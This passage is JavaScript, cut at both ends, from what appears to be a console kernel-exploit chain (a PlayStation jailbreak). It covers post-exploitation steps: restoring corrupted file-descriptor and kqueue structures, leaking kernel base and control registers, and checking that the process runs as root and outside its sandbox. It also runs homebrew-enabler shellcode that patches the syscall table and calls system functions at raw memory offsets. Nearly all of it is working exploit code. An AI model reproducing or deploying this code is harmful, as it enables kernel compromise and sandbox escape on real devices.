        ? (" wpClear=" + wpClear + " wpRestored=" + wpRestored)
        : (" wp=skip:" + wpSkip);
    }
    report("OOB RESTORED fd_ofiles/fd_ofileflags/fd_nfiles/fd_map; fdp=" + hex(fdp) +
      " td=" + hex(td) + " kbase=" + hex(kbase) +
      " kbaseAlign=" + (kbaseOk ? 1 : 0) +
      (kbaseOk ? (" cr4=" + hex(cr4) + " cr3=" + hex(cr3) +
                  " cr0raw=" + hex(cr0raw) +
                  " crit=0x" + (crit >>> 0).toString(16) +
                  " flag=0x" + (tdFlag >>> 0).toString(16))
               : " cr4=skip cr3=skip cr0raw=skip crit=skip flag=skip") +
      wpText);
  }
  /* Root-only target: after the fake fd table and kqueue are closed/restored,
     verify the credential patch with real libkernel syscalls.  getuid/geteuid
     must return 0; getpid confirms normal syscall dispatch and reports the
     current pid.  No HEN gate arm, no HEN/GoldHEN payload. */
  if (rootRequested) {
    try {
      const gu = sc(SYS_getuid, []);
      const ge = sc(SYS_geteuid, []);
      const gp = sc(SYS_getpid, []);
      rootUid = gu.i32 | 0;
      rootEuid = ge.i32 | 0;
      rootPid = gp.i32 | 0;
      /* sys585 = is_in_sandbox (fd_rdir != rootvnode).  sys253 is included
         only to expose the libkernel name-table mismatch; it is a different
         handler (capability-bit extractor), not the sandbox test. */
      try {
        const s585 = sc(SYS_sandbox585, []);
        sandbox585 = s585.i32 | 0;
        const s253 = sc(SYS_alt253, []);
        sandbox253 = s253.i32 | 0;
        report("OOB SYS585 sandboxed=" + (sandbox585 !== 0 ? 1 : 0) +
          " raw=" + sandbox585 + " sys253=" + sandbox253 +
          " (585 = fd_rdir != rootvnode)");
      } catch (sbErr) {
        report("OOB SYS585 FAIL " + String(sbErr && sbErr.message ? sbErr.message : sbErr));
      }
      rootOk = (jailOk && rootUid === 0 && rootEuid === 0) ? 1 : 0;
      rootNote = "uid=" + rootUid + " euid=" + rootEuid + " pid=" + rootPid +
        " sb585=" + sandbox585 + " sb253=" + sandbox253;
      report("OOB ROOT " + rootNote + " jail=" + jailOk +
        " kqClosed=" + kqClosed + " ok=" + rootOk);
    } catch (e) {
      rootNote = String(e && e.message ? e.message : e);
      report("OOB ROOT FAIL " + rootNote);
    }
  }
  if ((henRequested || rootRequested) && kqRequested)
    flushKqReports();
  if (henRequested && henShellcodePending) {
    if (!kqRequested || !kqRepairOk || !kqClosed || henSkip) {
      if (!henSkip) henSkip = "cleanup-not-ok";
      report("OOB HEN SHELLCODE skip " + henSkip + " kqRepair=" +
        kqRepairOk + " kqClosed=" + kqClosed +
        " warn=sysent661-temporary-gate-armed-cold-boot-required");
    } else {
      try {
        report("OOB HEN SHELLCODE start via=wobkot sites=25 sysent=11 tempGate=661");
        const r = runHenShellcode(henHenBase, henStock661);
        if (r.sigil === HEN_SC_SIGIL_FAIL)
          throw new Error("blob failed (sigil=0x0badf00d); sysent[661] " +
            "restore was attempted by the failure path; cold boot if unsure");
        if (r.sigil !== HEN_SC_SIGIL)
          throw new Error("sigil=0x" + r.sigil.toString(16) +
            "; sysent[661] may still be armed; cold boot required");
        henRan = true;
        henPatchOk = 1;
        henWpRestored = 1;
        henVerifyText =
          "sc-sites=25 sc-sysent=11 sc-tempgate=sysent661 sc-gate-restored=1 " +
          "sc-selfcheck=1 sc-sigil=1";
        report("OOB HEN SHELLCODE ok=1 how=" + r.how +
          " room=" + hex(r.room) + " sigil=1 gate=sysent661-restored");
      } catch (e) {
        henSkip = "shellcode:" + String(e && e.message ? e.message : e);
        report("OOB HEN SHELLCODE FAIL " + henSkip);
      }
    }
  }
  if (notifyRequested) {
    if (!kqRequested || !kqRepairOk) {
      notifyError = "kq-not-repaired";
      report("OOB NOTIFY0 skip " + notifyError);
    } else {
      try {
        /* Let the lazy notification initializer retry now that this
           process has root/prison0/Sony device access.  A previous failed
           call or an early initializer would otherwise leave its
           pthread_once guard set and its notification fds at -1. */
        if (jailOk) p.write4(base.add32(0x61598), 0);
        const nq = alloc(0xC30);
        nq.u8.fill(0);
        nq.dv.setUint32(0x10, 0xffffffff, true);
        nq.u8[0x2c] = 1;
        const put = function (off, s) {
          for (let i = 0; i < s.length && off + i < nq.u8.length; i++)
            nq.u8[off + i] = s.charCodeAt(i) & 0xff;
        };
        put(0x2d, "Direct notification0 test (no ELF loader)");
        put(0x42d, "cxml://psnotification/tex_default_icon_notification");
        let nerr = -1;
        try {
          if (typeof env.errnoNow === "function") nerr = env.errnoNow();
        } catch (_) {}
        const nr = env.callAddr(base.add32(0x6cf0),
          [0, nq.at, 0xC30, 0]);
        const rc = (nr && nr.i32 !== undefined) ? nr.i32 : -1;
        try {
          if (typeof env.errnoNow === "function") nerr = env.errnoNow();
        } catch (_) {}
        notifyResult = "result=" + String(rc) + " errno=" + String(nerr);
        notifyOk = (rc === 0) ? 1 : 0;
        if (!notifyOk) notifyError = "sceKernelSendNotificationRequest";
        report("OOB NOTIFY0 " + notifyResult + " ok=" + notifyOk);
      } catch (e) {
        notifyError = String(e && e.message ? e.message : e);
        report("OOB NOTIFY0 ERROR " + notifyError);
      }
    }
  }
  if (henRequested) {
    report("OOB HEN patch=" + (henPatchOk ? 1 : 0) +
      " ran=" + (henRan ? 1 : 0) +
      " wpRestored=" + henWpRestored +
      (henVerifyText ? (" " + henVerifyText) : "") +
      (henSkip ? (" skip=" + henSkip) : ""));
  }
  if (rootRequested) {
    report("OOB ROOT SUMMARY ok=" + rootOk + " " + rootNote +
      " jail=" + jailOk + " kqClosed=" + kqClosed +
      " SYS585_SANDBOXED=" + (sandbox585 > 0 ? 1 : (sandbox585 === 0 ? 0 : -1)) +
      (jailOk ? " GETUID0=1" : ""));
  }
  if (elfldrRequested) {
    report("OOB KEXEC GATE patch=" + (gateOk ? 1 : 0) +
      " ran=" + (gateRan ? 1 : 0) +
      (gateVerifyText ? (" " + gateVerifyText) : "") +
      (gateSkip ? (" skip=" + gateSkip) : ""));
  }
  if (aioProbeState) {
    report("OOB AIO HIT next=" + aioProbeState.next + "/" +
      aioProbeState.held + " hit=1");
  }
  if (umaExact) {
    if (kqRequested) {
      report("OOB KQ HIT x=" + (kqPair ? kqPair.x : -1) +
        " y=" + (kqPair ? kqPair.y : -1) +
        " kqFd=" + kqFd + " fakeFd=" + kqFakeFd +
        " phase=KQ_DONE");
      umaState.phase = "KQ_DONE";
      umaState.henReady = false;
    } else {
      report("OOB UMA HIT q=" + (umaState.qpos + 1) + "/" +
        umaState.queue.length + " phase=" + umaState.phase +
        " addr=" + hex(umaSlotAddr) + " hit=1" +
        (henRequested ? " hen=1" : ""));
      if (henRequested) {
        umaRestorePin(umaState);
      } else {
        umaState.henReady = true;
        umaState.henSlot = umaSlotAddr;
        umaState.phase = "HEN_READY";
        umaState.fCount = 1;
      }
    }
  }
  /* fdp has been restored, so fd so is valid again; close the route socket. */
  if (typeof so === "number" && so >= 0)
    try { sc(SYS_close, [so]); } catch (_) {}
  flushKqReports();
  return { ok: true,
           henPatchOk: (henRequested && henRan && henPatchOk) ? 1 : 0,
           henVerify: henVerifyText || "",
           henSkip: henSkip || "",
           kexecGateOk: (elfldrRequested && gateRan && gateOk) ? 1 : 0,
           gateVerify: gateVerifyText || "",
           gateSkip: gateSkip || "",
    notifyOk: (notifyRequested && notifyOk) ? 1 : 0,
    jailOk: ((notifyRequested || henRequested || rootRequested) && jailOk) ? 1 : 0,
    jailNote: jailNote,
    rootOnly: rootRequested ? 1 : 0,
    rootOk: (rootRequested && rootOk) ? 1 : 0,
    rootUid: rootUid,
    rootEuid: rootEuid,
    rootPid: rootPid,
    rootNote: rootNote,
    sandbox585: sandbox585,
    sandbox253: sandbox253,
    sandboxOk: (rootRequested && sandbox585 === 0) ? 1 : 0,
           notifyResult: notifyResult || "",
           notifyError: notifyError || "",
           kq: kqRequested ? 1 : 0,
           kbase: (kqRequested && kqKbase) ? hex(kqKbase) : "",
           kqAddr: (kqRequested && kqPair) ? hex(kqPair.yAddr) : "",
           kqFakeFd: kqRequested ? kqFakeFd : -1,
           kqRepair: kqRequested ? kqRepairOk : 0,
           kqOthers: kqRequested ? kqOtherCount : 0,
           kqRepairNote: kqRequested ? kqRepairNote : "",
           kqClosed: kqRequested ? kqClosed : 0,
           aio: umaExact ? umaSnapshot(umaState) : aioSnapshot() };
}
